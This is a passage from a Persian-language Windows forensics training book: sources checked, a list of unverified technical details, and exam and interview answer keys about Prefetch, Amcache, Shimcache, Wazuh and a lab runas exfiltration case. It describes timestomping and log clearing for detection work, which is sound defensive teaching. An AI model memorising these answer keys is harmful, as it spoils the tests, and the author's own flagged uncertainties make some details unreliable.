- **افزوده 8، hardening ریشه‌ای** : علت اصلی پرونده حساب مشترک `it.admin` است که چند نفر password اش را دارند. پیشنهاد : حساب admin شخصی برای هر نفر از helpdesk، Windows LAPS برای admin محلی، و rule ‏102241 برای دیدن هر runas با حساب admin روی ماشین کاربر. جزئیات AD در L2-06.
- **افزوده 9، ایستگاه تحلیل جدا** : در lab از WS02 استفاده کردیم. برای کار مشتری یک VM تحلیل خارج از دامنه‌ی مشتری، با EZ tools، Python و runtime ‏.NET، و یک volume رمزشده برای `C:\Cases`. در L2-07 که FLARE-VM می‌آید، همان VM می‌تواند این نقش را هم بگیرد.

### 10.3 منابعی که چک کردم

جست‌وجو در دو جلسه انجام شد : 12 دسامبر 2026 (جلسه‌ی قبلی، بخش‌های 1 و 2) و 13 دسامبر 2026 (این جلسه، بخش‌های 3 تا 10). منابع جلسه‌ی قبل را دوباره باز نکردم. هر جا این‌طور است، گفته‌ام.

| منبع | چه چیزی را تأیید کرد | جلسه |
|---|---|---|
| ‏Wazuh documentation، مرجع `localfile` (نسخه‌ی current و 4.2) | پیش‌فرض `only-future-events` برای eventchannel ‏`yes` است و از انتهای فعلی log شروع می‌کند. با `no` از bookmark ادامه می‌دهد. چرخش log در زمان توقف با `no` باعث خواندن از ابتدا می‌شود | این جلسه |
| ‏Google Groups ‏Wazuh، چند thread درباره‌ی rule‌های 501 تا 506 | ‏rule ‏506 در `0015-ossec_rules.xml` با متن «Agent stopped». منبع جامعه است، نه مستند رسمی | این جلسه |
| ‏Microsoft Learn، event 4648 | ‏4648 اغلب از runas و scheduled task می‌آید | این جلسه |
| ‏psmths.gitbook.io، صفحه‌ی 4624 | ‏runas یک logon نوع 2 با `LogonProcessName = seclogo` می‌سازد. منبع جامعه | این جلسه |
| ‏Elastic، rule ‏«Process Creation via Secondary Logon» | ‏logon از Secondary Logon با `svchost.exe`، `seclogon` و IpAddress ‏`::1`، و وصل کردن با TargetLogonId | این جلسه |
| ‏Sygnia، «Diving into the new Windows 11 PCA artifact» | مسیر و قالب `PcaAppLaunchDic.txt` : مسیر و زمان UTC با `\|`، قالب `YYYY-MM-DD HH:MM:SS.f`، encoding ‏ANSI ‏CP-1252، فقط اجرا از Explorer، از 22H2 | این جلسه |
| ‏thelocalh0st.github.io و andreafortuna.org درباره‌ی PCA | اختلاف درباره‌ی encoding ‏(UTF-16)، و ادعای این‌که زمان هنگام خروج process نوشته می‌شود | این جلسه |
| ‏darkcybe.gitbook.io و psmths.gitbook.io درباره‌ی Prefetch | زمان‌های فایل .pf حدود 10 ثانیه بعد از اجرای واقعی‌اند. ‏Windows 8 به بعد 8 زمان اجرا | این جلسه |
| ‏hellofriend-9f9.pages.dev، «Prefetch and Antiforensics on Windows 11» | ‏Prefetch نسخه‌ی 31 ‏(0x1F) روی build ‏26100. درباره‌ی پشتیبانی PECmd چیزی نمی‌گوید | این جلسه |
| ‏SANS blog ‏(mass triage، Amcache) و darkcybe درباره‌ی AmcacheParser | نام ستون‌ها مثل `SHA1`، `FullPath`، `FileKeyLastWriteTimestamp`. مستند رسمی ستون‌ها پیدا نشد | این جلسه |
| ‏Kroll، EULA و صفحه‌ی Enterprise License ‏KAPE | نسخه‌ی رایگان فقط غیرتجاری. برای شبکه‌ی شخص ثالث یا کار پولی Enterprise License لازم است | این جلسه |
| ‏Securelist ‏(Kaspersky)، «Forensic artifacts in Windows 11» و پوشش ثانویه‌اش | تغییر رفتار زمان‌های NTFS در 24H2 برای rename و move. فقط بخشی از متن اصلی را دیدم | هر دو جلسه |
| ‏README ‏MFTECmd ‏(آینه، نسخه‌ی 0.5) | ‏`-f` برای $MFT و $J و بقیه، `--csv`، `--de`، `--fls`. سوییچ `-m` در این آینه نبود | این جلسه |
| ‏README و صفحه‌ی ابزارهای Eric Zimmerman | نسخه‌های 2026.11 و build ‏.NET 10، رفع فشرده‌سازی Prefetch روی هر سیستم‌عامل | جلسه‌ی قبل، دوباره باز نشد |
| ‏Microsoft Incident Response Guidebook | ‏Amcache شاهد وجود است، نه اجرا | جلسه‌ی قبل |
| ‏L1-03، L1-05، L1-07، L2-01 همین کتاب | آدرس‌ها، VM ID‌ها، syntax ‏Hunt، SID ‏`m.ahmadi`، اسکریپت evidence، الگوی containment | داخلی |

### 10.4 جزئیاتی که مطمئن نیستم

این‌ها را در lab خودت چک کن. هر کدام که غلط بود، فصل را اصلاح کن.

1. نسخه‌ی 2026.11 و build ‏.NET 10 برای EZ tools، و نیاز به runtime ‏.NET 10. در این جلسه تأیید نشد.
2. پشتیبانی PECmd از Prefetch نسخه‌ی 31 روی 24H2. اگر PECmd خطا یا `Version` ناشناخته داد، این دلیلش است.
3. این‌که `Files referenced` در Prefetch فقط مال آخرین اجراست یا ترکیب اجراها.
4. فاصله‌ی دقیق `LastRun` داخل .pf با شروع واقعی process. فرض فصل : تقریبا برابر، و زمان فایل .pf حدود 10 ثانیه بعد.
5. ستون‌های دقیق AmcacheParser در نسخه‌ی فعلی، این‌که `ProductName` و `Publisher` با حروف کوچک ذخیره می‌شوند، و حد حدود 30 MB برای SHA1.
6. معنای ستون `Executed` در AppCompatCacheParser روی Windows 10 و 11.
7. ‏BAM : ثبت برنامه‌های console، این‌که زمان شروع است یا آخرین فعالیت یا پایان، حذف بعد از حدود 7 روز، و اختلاف چنددقیقه‌ای.
8. ‏PCA : encoding هر فایل، زمان در شروع یا خروج process، و ترتیب فیلدهای `PcaGeneralDb0.txt` که `L2-02-Invoke-EZParse.ps1` فرض کرده. یک منبع ثانویه ادعا کرده LECmd ‏PCA را parse می‌کند. تأییدش نکردم.
9. ‏SRUM : ثبت process زیر یک ثانیه، و گرد شدن `Timestamp` به دقیقه.
10. ‏ProcessName در 4648 برای runas ‏(`svchost.exe`)، و LogonType ‏2 برای runas معمولی در برابر 9 برای `runas /netonly`.
11. ‏ParentImage در Sysmon 1 برای process ای که runas ساخته. در فصل عمدا نیاوردم.
12. ‏ID و متن rule ‏506 در Wazuh 4.14.11، و این‌که alert آن به نام همان agent ثبت می‌شود یا manager. همچنین 61604 و 61614 در header فایل rule‌ها.
13. سایه افتادن rule‌های built-in روی 102241 ‏(4648) و 102215 ‏(Sysmon 1). با `wazuh-logtest` تست کن.
14. ‏Edge : نام فایل موقت `.crdownload` و ترتیب rename در USN، و هشدار دانلود HTTP.
15. انتقال MotW با Extract All در Explorer و وجود `ReferrerUrl` در Zone.Identifier فایل‌های داخل ZIP.
16. ‏Proxmox : عبور مسیر مطلق فایل با `qm set` و پشتیبانی گزینه‌ی `ro` برای دیسک `scsi`.
17. ‏ntfs-3g : mount ‏read-only یک volume ‏unclean بدون replay، و دسترسی به `$UsnJrnl:$J` با `streams_interface=windows`. ‏fallback با The Sleuth Kit در خود اسکریپت آمده.
18. سوییچ `-m` در MFTECmd برای $J. از آشنایی قبلی با ابزار است و در README آینه‌ای که دیدم نبود. با `MFTECmd.exe --help` چک کن.
19. سوییچ‌های SBECmd در نسخه‌ی 2026.11.
20. ستون‌های خروجی RECmd برای UserAssist و BAM ‏(`ValueData`، `ValueData2`، `ValueData3`) و این‌که plugin‌ها فایل CSV جدا هم می‌سازند یا نه.
21. ‏User-Agent دقیق curl ‏Windows در lab ‏(`curl/8.13.0` در فصل ساختگی است) و مقدار `ProductName` داخل PE.
22. این‌که Zeek ‏`request_body_len` کامل را ببیند وقتی `http.server` قبل از خواندن body جواب 501 می‌دهد.
23. ‏Kernel-General 12 و 13 به‌عنوان شاهد boot و shutdown، و رابطه‌شان با 6005 و 6006.
24. ثبت event 21 در LocalSessionManager برای logon کنسول با `Source Network Address: LOCAL`.
25. تغییرهای زمان NTFS در 24H2 طبق Kaspersky. فقط خلاصه را دیدم.
26. ‏ATT&CK v20.1 : ‏sub-technique جانشین T1562.001 زیر T1685، و ثابت ماندن T1048.003 و T1036.003 و T1070.004. نگاشت T1685.001 و T1685.005 از BASE-01 است.
27. نام فیلد `data.win.system.eventID` در Wazuh Discover برای query‌ها. در L1-07 همین شکل استفاده شده.
28. روشن بودن خودکار device encryption روی WS01 با 24H2. انتظار : خاموش، چون VM است. با `manage-bde -status C:` چک کن.
29. نیاز به exclusion ‏Defender روی WS02 برای پوشه‌ی پرونده.
30. ‏AppID ‏Quick Access ‏(`f01b4d95cf55d32a`). در منابع جامعه رایج است. با خروجی JLECmd خودت تطبیق بده.
31. مدت نگهداری داده در SRUM ‏(کلید جواب، سؤال 17). منابع عدد یکسانی نمی‌دهند.

## کلید جواب امتحان

**1** : ب) Amcache.
‏Amcache مسیر و SHA1 را دارد، ولی با inventory و نصب هم پر می‌شود. Prefetch، UserAssist و PCA هر سه با اجرا نوشته می‌شوند.

**2** : ج) `$SI LastModified` خود فایل.
نه زمان اجرا، نه زمان نوشتن cache. در پرونده‌ی ما این زمان اکتبر 2026 بود، زمان build ‏curl.exe.

**3** : ب) SYSTEM، `Services\bam\State\UserSettings\<SID>`.
زیر `ControlSet001` در hive آفلاین. یک subkey برای هر SID.

**4** : ‏Windows Server. Prefetch روی سرور به‌طور پیش‌فرض خاموش است.
روی DC01 برای اثبات اجرا باید به Amcache، Shimcache، event log ‏(4688، Sysmon 1)، SRUM اگر هست، و حافظه تکیه کنی. «Prefetch ندارد» روی سرور هیچ چیز را رد نمی‌کند.

**5** : ‏`del` دستور داخلی cmd.exe است و process جدا نمی‌سازد. Prefetch برای process‌ها نوشته می‌شود.
‏`wevtutil.exe` یک exe جداست، پس .pf دارد. اثر `del` را در USN ‏(`FileDelete`) و $MFT ‏(`InUse = False`) پیدا می‌کنی.

**6** : فقط اجرا از Explorer : دابل‌کلیک، Start menu، taskbar. از Windows 11 ‏22H2.
فایل اصلی `C:\Windows\appcompat\pca\PcaAppLaunchDic.txt`، با مسیر و زمان UTC جدا با `|`. اجرا از cmd یا PowerShell در آن نیست.

**7** : ‏`-m` با مسیر $MFT همان volume.
مثلا `MFTECmd.exe -f '...\$Extend\$J' -m '...\$MFT' --csv ...`. بدون آن فقط شماره‌ی entry پدر را داری (بخش 10.4، مورد 18).

**8** : روی ماشین روشن تغییرهای تازه‌ی registry اول در transaction log نوشته می‌شوند و بعدا به hive می‌رسند.
بدون `.LOG1` و `.LOG2`، ممکن است UserAssist، BAM یا RunMRU ساعت‌های آخر را نداشته باشی. ابزارهای Zimmerman ‏log‌ها را در حافظه اعمال می‌کنند، به شرط این‌که کنار hive باشند.

**9** : نشانه‌ی قوی timestomp.
‏`Created0x10` در 2019 ولی `Created0x30` در 2027 : ‏SI قبل از FN است (`SI<FN = True`). ‏FN را kernel در ساخت می‌نویسد و با API معمولی عوض نمی‌شود.
کسر ثانیه‌ی صفر به‌تنهایی چیزی نیست، ولی کنار SI<FN وزن دارد.
مسیر هم مشکوک است : exe با نام svchost در `ProgramData\Microsoft\Crypto`.
قدم بعد : USN برای `FileCreate` این entry ‏(زمان واقعی ساخت)، Prefetch و Amcache برای اجرا، و Sysmon 2 اگر در SIEM هست. hash را از Amcache بگیر.

**10** : نه لزوما.
‏Prefetch فقط 8 زمان آخر را نگه می‌دارد. با RunCount ‏23، اولین اجرا قبل از 6 فوریه بوده.
فایل .pf در 2 نوامبر 2026 ساخته شده، یعنی اولین اجرایی که هنوز در Prefetch ثبت است حدود آن زمان است، مگر .pf پاک و دوباره ساخته شده باشد.
در گزارش : «اولین اجرای ثبت‌شده حدود 2026-11-02 10:21 است، بر اساس زمان ساخت فایل .pf. ادعای کاربر با این سازگار نیست.» USN را هم ببین، اگر آن‌قدر عقب می‌رود.

**11** : در 14:22:48 زیر SID ‏`...-1151`، که در این lab ‏`it.admin` است. اجرای 14:02 زیر `s.rahimi` بود.
چیزهایی که نمی‌توانی بگویی : آدم پشت صفحه‌کلید، تعداد اجراها زیر هر SID ‏(BAM فقط آخرین زمان را دارد)، این‌که زمان شروع است یا آخرین فعالیت، و session دقیق (LogonId).
قدم بعد : 4624 و 4648 برای it.admin در همان ساعت، Prefetch ‏PSEXEC64.EXE، و روی ماشین مقصد سرویس PSEXESVC.

**12** : ‏Shimcache این collection تا shutdown ‏2027-01-15 17:02:13 را پوشش می‌دهد.
هیچ چیز از 18 ژانویه، چون ماشین از 08:20:41 روشن بوده و cache فقط در shutdown نوشته می‌شود. درباره‌ی 18 ژانویه Shimcache بی‌شاهد است.

**13** :

```text
agent.name:("WS01" OR "WS02") AND data.win.system.eventID:(1102 OR 104)
```

کجا : Wazuh dashboard، Discover، بازه‌ی Last 7 days، index ‏`wazuh-alerts-*`.
اگر این event‌ها زیر `log_alert_level` باشند، در alerts نیستند. آن وقت archives را جست‌وجو کن، اگر روشن است.
یک تله : اگر agent قبل از پاک شدن متوقف شده بود، مثل INC-2027-002، این query هیچ چیز پیدا نمی‌کند. جواب را از دیسک بگیر.

**14** :

```yaml
title: Renamed fsutil.exe execution
id: 6b1d0f7e-4c2a-4e59-9b0e-2f1a7c3d5e10
status: experimental
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    OriginalFileName: 'fsutil.exe'
  filter_name:
    Image|endswith: '\fsutil.exe'
  condition: selection and not filter_name
level: high
tags:
  - attack.stealth
  - attack.t1036.003
```

کلید : `OriginalFileName` از PE می‌آید و با rename عوض نمی‌شود. فقط در Sysmon 1 هست، نه 4688. همان الگوی rule ‏102201.

**15** :

```powershell
C:\Tools\EZ\EvtxECmd.exe -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\System32\winevt\Logs --csv C:\Cases\INC-2027-002\parsed\Evtx --csvf logon-clear.csv --inc 1102,104,4624,4634
```

کجا : WS02. تأیید : در CSV ستون `EventId` فقط همین چهار مقدار را داشته باشد. ‏104 از System می‌آید، بقیه از Security.

**16** : برنامه :
1. روشنش نکن. روشن کردن Prefetch، USN، event log و Shimcache را عوض می‌کند.
2. ‏recovery key ‏BitLocker را از AD یا Entra ID بگیر. بدون آن image بی‌فایده است.
3. دیسک را بیرون بیاور و با write blocker سخت‌افزاری image بگیر، با hash. اگر دیسک لحیم‌شده است، از محیط boot فورنزیک با حالت read-only و با ثبت کامل.
4. ‏image را آفلاین با recovery key باز کن، روی کپی.
5. ‏triage collection از image ‏(`L2-02-collect-from-image.sh` روی image ‏unlock شده)، بعد parse.
بهتر از ماشین روشن : Shimcache کامل است، چون آخرین بار با shutdown نوشته شده. hive‌ها تمیزند. هیچ ابزاری روی ماشین اثر نگذاشته.
از دست رفته : حافظه، و هر چیزی که فقط در حافظه بود. اگر `hiberfil.sys` هست، بخشی از حافظه‌ی قدیمی در آن است (L2-03).
‏artifact‌های rclone : Prefetch، Amcache، Shimcache، و فایل config آن در پروفایل کاربر (`rclone.conf`). config نشان می‌دهد به کجا وصل می‌شد. محتوایش حساس است.

**17** : ‏35 روز قبل :
احتمالا هستند : Prefetch، اگر ماشین بیش از 1024 برنامه‌ی مختلف اجرا نکرده باشد. Amcache. Shimcache. UserAssist اگر از Explorer اجرا شده. LNK و Jump List اگر فایلی باز شده. SRUM، که طبق منابع جامعه معمولا چند هفته را نگه می‌دارد (مدت دقیق را در بخش 10.4 نامطمئن آورده‌ام).
احتمالا نیستند : BAM ‏(حدود 7 روز)، USN روی کلاینت پرکار، event log‌های پرحجم مثل Security اگر اندازه‌اش پیش‌فرض مانده.
منبع بیرون از فهرست : log‌های خود AnyDesk. نرم‌افزارهای remote access معمولا log اتصال دارند، با IP و ID طرف مقابل. مسیر دقیقش را از مستند خود AnyDesk بگیر، از حافظه ننویس. برای هر ابزار remote access باید جدا پیدایش کنی.
‏Zeek و firewall هم، اگر retention آن‌قدر هست.

**18** : جواب نمونه :
«Shimcache روی دیسک فقط در shutdown نوشته می‌شود. collection ما از ماشین روشن است. پس Shimcache چیزی درباره‌ی این session نمی‌داند. نبودن در آن شاهد نیست.»
اول چک می‌کنم : زمان آخرین shutdown و boot در System.evtx ‏(Kernel-General 13 و 12)، و مقایسه با بازه‌ی رویداد.
بعد : Prefetch، PCA، UserAssist، BAM و Amcache. و اگر لازم شد، حافظه.
آنچه مصاحبه‌گر می‌سنجد : این‌که «نبود» را با «نشد» یکی نکنی، و زیر فشار مدیر کوتاه نیایی.

**19** : یکی از دو اجرا از Explorer نبود. UserAssist فقط اجرای Explorer را می‌شمارد، Prefetch همه را.
قدم بعد : BAM برای همه‌ی SID‌ها، نه فقط A. SRUM برای SID و ترافیک. PCA. event log برای 4624 و 4648 در زمان اجرای دوم. RunMRU و PSReadLine history.
نتیجه‌ی احتمالی : اجرای دوم از خط فرمان، شاید با حساب دیگر. «A دو بار اجرا کرد» از این داده‌ها در نمی‌آید.

**20** : دو اشکال :
1. «کاربر m.ahmadi» : artifact‌ها حساب و session می‌دهند، نه آدم. و در این پرونده اجرای آپلود زیر حساب `it.admin` بود، نه `m.ahmadi`.
2. «501 یعنی داده خارج نشد» : `request_body_len` ‏48213 بود، برابر اندازه‌ی فایل. داده روی سیم رفت. 501 فقط جواب سرور است.
جمله‌ی درست : «در 09:05:51 برنامه‌ی BonusCalc.exe با token حساب CORP\it.admin، در session ای که از داخل session کنسول CORP\m.ahmadi با runas باز شده بود، 48213 بایت با HTTP PUT به 10.10.99.5 فرستاد. این برابر اندازه‌ی Q4_Bonus_2026.xlsx است. سرور جواب 501 داد. هویت آدمی که پشت صفحه‌کلید بود از شواهد دیسک ثابت نمی‌شود.»

## کلید جواب مصاحبه

### 1. ‏[L1] فرق Prefetch و Amcache

جواب نمونه :
- ‏Prefetch با اجرا نوشته می‌شود. نام exe، مسیر (در hash)، تعداد اجرا، تا 8 زمان آخر، و فایل‌هایی که process در 10 ثانیه‌ی اول باز کرد.
- ‏Amcache یک hive است با مسیر، SHA1، اندازه و metadata ‏PE. با اجرا هم پر می‌شود، ولی با inventory و نصب هم.
- پس Prefetch شاهد اجراست، Amcache شاهد وجود و هویت.
- ‏Prefetch کاربر ندارد. Amcache هم ندارد.

چه چیزی را می‌سنجد : این‌که artifact را با «چه چیزی ثابت می‌کند» بشناسی، نه با «کجاست».
جواب ضعیف : «هر دو نشان می‌دهند برنامه اجرا شده.» این همان اشتباهی است که Amcache را به‌جای اثبات اجرا در گزارش می‌برد.
سؤال بعدی : «اگر exe پاک شده باشد، کدام هویتش را نگه می‌دارد؟» جواب کوتاه : Amcache، با SHA1. Prefetch فقط نام و مسیر را دارد.

### 2. ‏[L1] ‏USN journal

جواب نمونه :
- یک log در `$Extend\$UsnJrnl:$J` که NTFS هر تغییر فایل را با زمان و دلیل در آن می‌نویسد : ساخت، rename، پاک شدن، تغییر داده و stream.
- در timeline دو چیز اضافه می‌کند : فایل‌هایی که دیگر نیستند، و ترتیب دقیق تغییرها.
- برای سؤال اجرا : ساخت فایل .pf یک زمان مستقل برای اولین اجراست.
- محدودیت : اندازه‌ی محدود، روی کلاینت پرکار شاید چند روز. حساب کاربر ندارد.

چه چیزی را می‌سنجد : آشنایی با NTFS فراتر از زمان‌های Explorer.
جواب ضعیف : «log تغییرات فایل است.» درست ولی بی‌کاربرد. مصاحبه‌گر می‌خواهد ببیند از آن چه چیزی بیرون می‌کشی.
سؤال بعدی : «اگر فقط $J را داری و $MFT را نه؟» جواب کوتاه : نام فایل و شماره‌ی entry پدر را داری، مسیر کامل را نه. با `-m` و $MFT مسیر ساخته می‌شود.

### 3. ‏[L2] ‏walk me through : اثبات اجرا، زمان و حساب

جواب نمونه :
- اول سؤال را سه تکه می‌کنم : وجود، اجرا و زمان، حساب.
- ‏acquisition : اگر ممکن است snapshot یا image، وگرنه triage collection با زمان شروع ثبت‌شده. hash و evidence log.
- وجود و هویت : $MFT، USN، Amcache ‏SHA1.
- اجرا و زمان : Prefetch، PCA، UserAssist، ساخت .pf در USN. اگر log هست، Sysmon 1 یا 4688.
- حساب : UserAssist از NTUSER، BAM زیر SID، SRUM، و 4624 و 4648 در همان زمان.
- تعدادها را بین artifact‌ها تطبیق می‌دهم. اختلاف یعنی راه اجرای دیگر.
- همه را در یک mini timeline با ستون «معنای زمان».
- جواب با جدول ادعا و سطح اطمینان، و یک خط «ثابت نشده» برای آدم پشت صفحه‌کلید.

چه چیزی را می‌سنجد : روش، نه فهرست ابزار. و این‌که هر artifact را در جای درستش بگذاری.
جواب ضعیف : «KAPE می‌زنم و در Timeline Explorer نگاه می‌کنم.» ابزار است، روش نیست. نمی‌گوید کدام artifact چه چیزی را ثابت می‌کند.
سؤال بعدی : «اگر Prefetch خاموش باشد؟» جواب کوتاه : سرور یا ماشین hardened. تکیه بر Amcache برای هویت، BAM و UserAssist برای حساب، PCA، SRUM، log، و حافظه. اطمینان پایین‌تر و صادقانه گفته می‌شود.

### 4. ‏[L2] «من هرگز آن فایل را اجرا نکردم»

جواب نمونه :
- اول جمله را تفکیک می‌کنم : فایل روی ماشین بود؟ اجرا شد؟ در session حساب او؟
- اول UserAssist و BAM همان کاربر را می‌بینم، چون مستقیم به حساب او وصل‌اند. بعد Prefetch برای زمان‌ها.
- بعد session‌ها در همان زمان : 4624، 4648، LocalSessionManager. کسی دیگر روی ماشین بود؟ runas بود؟ RDP بود؟
- قفل صفحه، 4800 و 4801، اگر audit شان روشن است.
- و این امکان که ادعایش درست باشد : اجرا از scheduled task، service یا حساب دیگر.

چه چیزی را می‌سنجد : بی‌طرفی. تحلیل‌گر forensics دنبال حقیقت است، نه دنبال اثبات گناه.
جواب ضعیف : «Prefetch را می‌بینم. اگر اجرا شده، دروغ می‌گوید.» Prefetch کاربر ندارد. در INC-2027-002 همین منطق یک نفر را به‌خاطر کار حساب دیگری مقصر می‌کرد.
سؤال بعدی : «UserAssist او یک اجرا دارد. کافی است؟» جواب کوتاه : برای «در session حساب او از Explorer اجرا شد» بله. برای «خودش اجرا کرد» نه. session باز و بدون قفل هم همین را می‌سازد.

### 5. ‏[L2] ‏«Shimcache فایل را نشان می‌دهد، پس اجرا شده؟»

جواب نمونه :
- نه به‌تنهایی.
- ‏Shimcache یعنی سیستم سازگاری فایل را دیده. با اجرا، و گاهی با دیدن فایل بدون اجرا.
- ستون Executed روی Windows 10 و 11 محل بحث است. سرنخ است، نه اثبات.
- زمان آن زمان تغییر فایل است، نه اجرا.
- ارزشش : وجود فایل، حتی پاک‌شده، و ترتیب entry‌ها.
- برای اجرا Prefetch، PCA، UserAssist یا log می‌خواهم.

چه چیزی را می‌سنجد : این سؤال تله است. جواب «بله» که در خیلی از دوره‌های قدیمی آمده، روی Windows 10 به بعد غلط است.
جواب ضعیف : «بله، Shimcache شاهد اجراست و زمان اجرا را می‌دهد.» دو اشتباه در یک جمله.
سؤال بعدی : «و اگر Shimcache فایل را نشان ندهد؟» جواب کوتاه : اول آخرین shutdown را چک می‌کنم. روی ماشین روشن، entry‌های session فعلی هنوز روی دیسک نیستند.

### 6. ‏[L2] ‏agent سی دقیقه ساکت است

جواب نمونه :
- آخرین event آن agent را می‌خوانم. «agent stopped» ‏(506) یعنی کسی یا چیزی سرویس را متوقف کرد. «disconnected» یعنی ارتباط قطع شد.
- رویدادهای چند دقیقه قبل از سکوت را می‌بینم : logon تازه، 4648، runas، دستور sc یا net.
- از منبع مستقل نگاه می‌کنم : Zeek و firewall برای همان IP. host هنوز روی شبکه فعال است؟
- اگر هیچ change window ای نیست و شواهد مشکوک است، ticket با اولویت امنیتی، نه فقط تیم desktop.
- قبل از روشن کردن دوباره‌ی agent، فکر می‌کنم : evidence لازم دارم؟ snapshot یا collection اول.

چه چیزی را می‌سنجد : این‌که کور شدن SIEM را رویداد امنیتی ببینی.
جواب ضعیف : «ticket برای تیم desktop باز می‌کنم که agent را restart کنند.» در INC-2027-002 همین یعنی گم شدن کل پرونده.
سؤال بعدی : «وقتی agent دوباره وصل شود، event‌های زمان سکوت می‌آیند؟» جواب کوتاه : در Wazuh با پیش‌فرض `only-future-events = yes` برای eventchannel نه. با `no` بله، از bookmark. ولی log پاک‌شده در هر حال برنمی‌گردد.

### 7. ‏[L2] تشخیص timestomp

جواب نمونه :
- مقایسه‌ی `$STANDARD_INFORMATION` با `$FILE_NAME`. ‏SI را API معمولی عوض می‌کند، FN را kernel می‌نویسد.
- ‏SI created قبل از FN created ‏(`SI<FN` در MFTECmd) نشانه‌ی قوی است.
- ‏USN : زمان `FileCreate` در journal با Created فایل جور است؟
- ‏Sysmon 2 اگر هست.
- گمراه‌کننده‌ها : فایل extract شده از ZIP، که Modified قبل از Created دارد و کسر ثانیه‌ی صفر. فایل کپی‌شده، که Modified قدیمی دارد. نصب‌کننده‌ها که زمان اصلی را برمی‌گردانند.
- ابزارهای پیشرفته FN را هم عوض می‌کنند، مثلا با move بعد از تغییر SI. پس USN مستقل‌ترین شاهد است.

چه چیزی را می‌سنجد : شناخت false positive‌ها. junior هر Modified قبل از Created را timestomp می‌بیند.
جواب ضعیف : «اگر زمان تغییر قبل از ساخت باشد، timestomp شده.» هر فایل extract شده از ZIP همین را دارد.
سؤال بعدی : «24H2 چیزی را عوض کرده؟» جواب کوتاه : طبق تحلیل Kaspersky، رفتار زمان‌ها در rename و move عوض شده. قبل از حکم دادن روی FN بعد از rename، در lab همان build تست می‌کنم.

### 8. ‏[L2] ‏VM در برابر لپ‌تاپ با BitLocker

جواب نمونه :
- ‏VM : snapshot با حافظه (`--vmstate`)، image از snapshot نه از دیسک زنده، با hash. ماشین لمس نمی‌شود.
- لپ‌تاپ روشن با BitLocker : volume باز است. اول حافظه، بعد live triage یا image منطقی از volume باز. ابزار روی ماشین اثر می‌گذارد، پس زمان را ثبت می‌کنم.
- لپ‌تاپ خاموش با BitLocker : روشنش نمی‌کنم. recovery key از AD یا Entra، image با write blocker، باز کردن آفلاین روی کپی.
- همیشه : hash، evidence log، chain of custody، کار روی کپی.

چه چیزی را می‌سنجد : این‌که order of volatility و رمزگذاری را با هم در نظر بگیری.
جواب ضعیف : «لپ‌تاپ را خاموش می‌کنم و دیسک را image می‌گیرم.» حافظه از دست رفت، و اگر recovery key نیست، image رمزشده بی‌فایده است.
سؤال بعدی : «ماشین روشن را خاموش کنی چه چیزی روی دیسک عوض می‌شود؟» جواب کوتاه : Shimcache نوشته می‌شود، hive‌ها flush می‌شوند، event‌های shutdown اضافه می‌شوند، و حافظه از بین می‌رود.

### 9. ‏[L3] ‏«Security پاک شده، پس درباره‌ی logon چیزی نداریم»

جواب نمونه :
- موافق نیستم.
- خود 1102 حساب و LogonId پاک‌کننده را دارد. آن LogonId را در SIEM، اگر قبل از پاک شدن event رسیده، پیدا می‌کنم.
- ‏log بعد از 1102 ادامه دارد. logoff همان session و logon‌های بعدی آن‌جاست.
- ‏log‌های دیگر پاک نشده‌اند : LocalSessionManager، RemoteConnectionManager، System، Sysmon اگر فقط Security پاک شده.
- ‏artifact‌های غیر log : BAM زیر SID‌ها، UserAssist، RunMRU، SRUM، ProfileList.
- ‏DC : 4768 و 4769 و 4776 برای همان حساب و ماشین روی DC، که مهاجم روی آن نبوده.
- ‏VSS : اگر shadow copy قدیمی‌تر هست، نسخه‌ی قبلی Security.evtx در آن است.

چه چیزی را می‌سنجد : این تله است. جواب کوتاه «درست است» نشان می‌دهد فقط log را منبع حقیقت می‌دانی.
جواب ضعیف : «بله، باید از SIEM بگیریم.» و اگر agent قبلش متوقف شده بود، پرونده می‌ماند بی‌جواب.
سؤال بعدی : «کدام event روی DC به logon روی WS01 وصل می‌شود؟» جواب کوتاه : 4768 و 4769 ‏Kerberos برای حساب و ماشین مبدأ، یا 4776 برای NTLM. برای runas با حساب دامنه، DC باید ticket داده باشد.

### 10. ‏[L3] طراحی triage collection برای 200 endpoint

جواب نمونه :
- ‏artifact‌ها : hive‌ها با transaction log، Amcache، Prefetch، PCA، SRUM، event log‌ها، $MFT، $J، $LogFile، NTUSER و UsrClass هر کاربر، Recent و Jump List، PSReadLine، history مرورگر، Recycle Bin، task‌ها و service‌ها.
- ابزار : Velociraptor ‏offline collector یا از طریق server، چون open source است و $MFT و $J را خام می‌خواند. KAPE فقط با Enterprise License در کار پولی.
- ‏SAM و SECURITY فقط اگر پرونده لازم دارد. داده‌ی حساس.
- حجم : حدود 1 تا 5 GB هر ماشین. برای 200 ماشین، فضای ذخیره و پهنای باند را حساب می‌کنم.
- حقوقی : مجوز کتبی مشتری برای collection، اطلاع به DPO یا مسئول حریم خصوصی، و قاعده‌ی نگهداری و حذف.
- اعلام قبلی به تیم مانیتورینگ، چون collection شبیه حمله است.
- ‏hash هر بسته و ثبت در evidence log به‌صورت خودکار.

چه چیزی را می‌سنجد : مقیاس، license و حریم خصوصی، نه فقط فهرست artifact.
جواب ضعیف : «KAPE با target ‏!SANS_Triage روی همه.» در پروژه‌ی پولی بدون license نقض قرارداد است، و درباره‌ی داده‌ی شخصی هیچ نمی‌گوید.
سؤال بعدی : «اگر 30 ماشین BitLocker دارند و خاموش‌اند؟» جواب کوتاه : collection از روی ماشین روشن، یا recovery key و image. تصمیم با مشتری، چون روشن کردن ماشین evidence را عوض می‌کند.

### 11. ‏[L3] ‏image کامل یا triage

جواب نمونه :
- ‏triage برای سرعت و مقیاس : سؤال مشخص، چند ده ماشین، جواب در ساعت.
- ‏image کامل وقتی :
- احتمال دادگاه یا اختلاف حقوقی است.
- نیاز به بازیابی فایل پاک‌شده از فضای خالی یا carving هست.
- مهاجم anti-forensics کرده و باید slack و فضای خالی را دید.
- ماشین قرار است پاک یا بازگردانده شود و دیگر در دسترس نیست.
- در هر حال : اول triage برای جواب سریع، image هم‌زمان یا بعد برای حفظ.
- در VM هزینه‌ی image کم است، پس می‌گیرم.

چه چیزی را می‌سنجد : trade-off بین سرعت و کامل بودن، و فکر کردن به آینده‌ی evidence.
جواب ضعیف : «همیشه image کامل.» در حادثه‌ی 200 ماشین، یعنی هیچ جوابی تا چند روز.
